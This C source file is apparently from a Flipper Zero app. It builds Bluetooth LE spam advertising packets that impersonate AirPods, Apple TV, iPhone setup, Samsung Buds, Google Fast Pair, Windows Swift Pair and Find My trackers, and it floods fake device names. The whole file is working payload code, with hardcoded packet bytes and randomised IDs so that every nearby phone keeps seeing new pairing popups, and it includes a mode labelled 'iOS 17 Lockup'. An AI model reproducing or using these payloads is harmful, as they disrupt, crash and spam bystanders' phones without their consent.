#include "payloads.h"

#include <furi.h>
#include <furi_hal_random.h>
#include <string.h>

/* Packet layouts reverse-engineered by the BLE spam community:
 * - Apple Continuity (proximity pair / nearby action) by ECTO-1A, Spooks4576, Willy-JL
 * - Samsung EasySetup, Google Fast Pair, MS Swift Pair by simondankelmann/Bluetooth-LE-Spam
 * - Find My by the AirTag-clone crowd
 * All of them are plain legacy AD structures, <=31 bytes.
 */

static const SpamMode modes[SPAM_MODE_COUNT] = {
    {"ALL / SINK",     ModeKindSink,      0x00},
    {"AirPods Pro",    ModeKindPair,      0x0E},
    {"AirPods 3",      ModeKindPair,      0x13},
    {"AirPods Max",    ModeKindPair,      0x0A},
    {"Powerbeats Pro", ModeKindPair,      0x03},
    {"Beats Buds",     ModeKindPair,      0x11},
    {"Beats Fit Pro",  ModeKindPair,      0x14},
    {"Apple TV Setup", ModeKindNearby,    0x01},
    {"Apple TV Pair",  ModeKindNearby,    0x06},
    {"HomePod Setup",  ModeKindNearby,    0x0B},
    {"New iPhone",     ModeKindNearby,    0x09},
    {"New iPad",       ModeKindNearby,    0x0A},
    {"Apple Watch",    ModeKindNearby,    0x0D},
    {"iOS 17 Lockup",  ModeKindPair,      0x75},
    {"Android FastPair", ModeKindFastPair, 0x00},
    {"Samsung Buds",   ModeKindEasySetup, 0x0E},
    {"Samsung Watch",  ModeKindEasySetup, 0x0F},
    {"Windows SwiftPair", ModeKindSwiftPair, 0x00},
    {"Find My",        ModeKindFindMy,    0x10},
    {"Name Flood",     ModeKindNameFlood, 0x00},
};

static const char* flood_names[] = {
    "AirPods Pro", "Galaxy Buds", "Free WiFi", "Samsung TV", "JBL Flip 6",
    "Pixel Buds", "Tesla Model 3", "Mi Band 8", "Sony WH-1000XM5",
    "Xbox Controller", "Tile Mate", "SmartTag2",
};

static uint8_t build_pair(uint8_t model, uint8_t* out) {
    static const uint8_t base[31] = {
        0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x01, 0x02, 0x20, 0x0E, 0x20,
        0xAA, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[9] = model;
    return sizeof(base);
}

static uint8_t build_nearby(uint8_t action, uint8_t* out) {
    static const uint8_t base[31] = {
        0x1E, 0xFF, 0x4C, 0x00, 0x0F, 0x05, 0x01, 0x10, 0x20, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    memcpy(out, base, sizeof(base));
    out[6] = action;
    furi_hal_random_fill_buf(&out[8], 3); /* auth tag */
    return sizeof(base);
}

static uint8_t build_fastpair(uint8_t* out) {
    /* 24-bit model id, random so every phone sees a "new" device */
    uint8_t model[3];
    furi_hal_random_fill_buf(model, sizeof(model));
    const uint8_t pkt[12] = {
        0x03, 0x03, 0x2C, 0xFE, 0x06, 0x16, 0x2C, 0xFE,
        model[0], model[1], model[2], 0x00,
    };
    memcpy(out, pkt, sizeof(pkt));
    return sizeof(pkt);
}

static uint8_t build_easysetup(uint8_t role, uint8_t* out) {
    uint8_t pkt[28] = {
        0x1B, 0xFF, 0x75, 0x00, 0x01, 0x00, 0x02, 0x00, 0x01, 0x01,
        0xFF, 0x00, 0x00, 0x43, 0x02, role,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    };
    furi_hal_random_fill_buf(&pkt[17], 4);
    memcpy(out, pkt, sizeof(pkt));
    return sizeof(pkt);
}

static uint8_t build_swiftpair(uint8_t* out) {
    static const char* names[] = {"Flip", "AirPods", "MX Keys", "Xbox Pad"};
    const char* n = names[furi_hal_random_get() % COUNT_OF(names)];
    uint8_t nl = strlen(n);
    uint8_t i = 0;
    out[i++] = 0x03;
    out[i++] = 0x03;
    out[i++] = 0x53;
    out[i++] = 0xFE;
    out[i++] = nl + 3;
    out[i++] = 0x16;
    out[i++] = 0x53;
    out[i++] = 0xFE;
    out[i++] = 0x01;
    out[i++] = 0x06;
    memcpy(&out[i], n, nl);
    i += nl;
    return i;
}

static uint8_t build_findmy(uint8_t status, uint8_t* out) {
    const uint8_t head[8] = {0x1E, 0xFF, 0x4C, 0x00, 0x12, 0x19, 0x10, status};
    memcpy(out, head, sizeof(head));
    furi_hal_random_fill_buf(&out[8], SPAM_MAX_PACKET - 8);
    return SPAM_MAX_PACKET;
}

static uint8_t build_nameflood(uint8_t* out) {
    const char* n = flood_names[furi_hal_random_get() % COUNT_OF(flood_names)];
    uint8_t nl = strlen(n);
    if(nl > 27) nl = 27;
    uint8_t i = 0;
    out[i++] = 0x02;
    out[i++] = 0x01;
    out[i++] = 0x06;
    out[i++] = nl + 1;
    out[i++] = 0x09;
    memcpy(&out[i], n, nl);
    i += nl;
    return i;
}

uint8_t payload_build(uint8_t mode_index, uint8_t* out) {
    if(mode_index >= SPAM_MODE_COUNT) mode_index = 0;
    const SpamMode* m = &modes[mode_index];

    switch(m->kind) {
    case ModeKindPair:
        return build_pair(m->param, out);
    case ModeKindNearby:
        return build_nearby(m->param, out);
    case ModeKindFastPair:
        return build_fastpair(out);
    case ModeKindEasySetup:
        return build_easysetup(m->param, out);
    case ModeKindSwiftPair:
        return build_swiftpair(out);
    case ModeKindFindMy:
        return build_findmy(m->param, out);
    case ModeKindNameFlood:
        return build_nameflood(out);
    case ModeKindSink:
    default: {
        uint8_t pick = 1 + (furi_hal_random_get() % (SPAM_MODE_COUNT - 1));
        return payload_build(pick, out);
    }
    }
}

const char* payload_mode_name(uint8_t index) {
    if(index >= SPAM_MODE_COUNT) index = 0;
    return modes[index].name;
}

uint8_t payload_mode_count(void) {
    return SPAM_MODE_COUNT;
}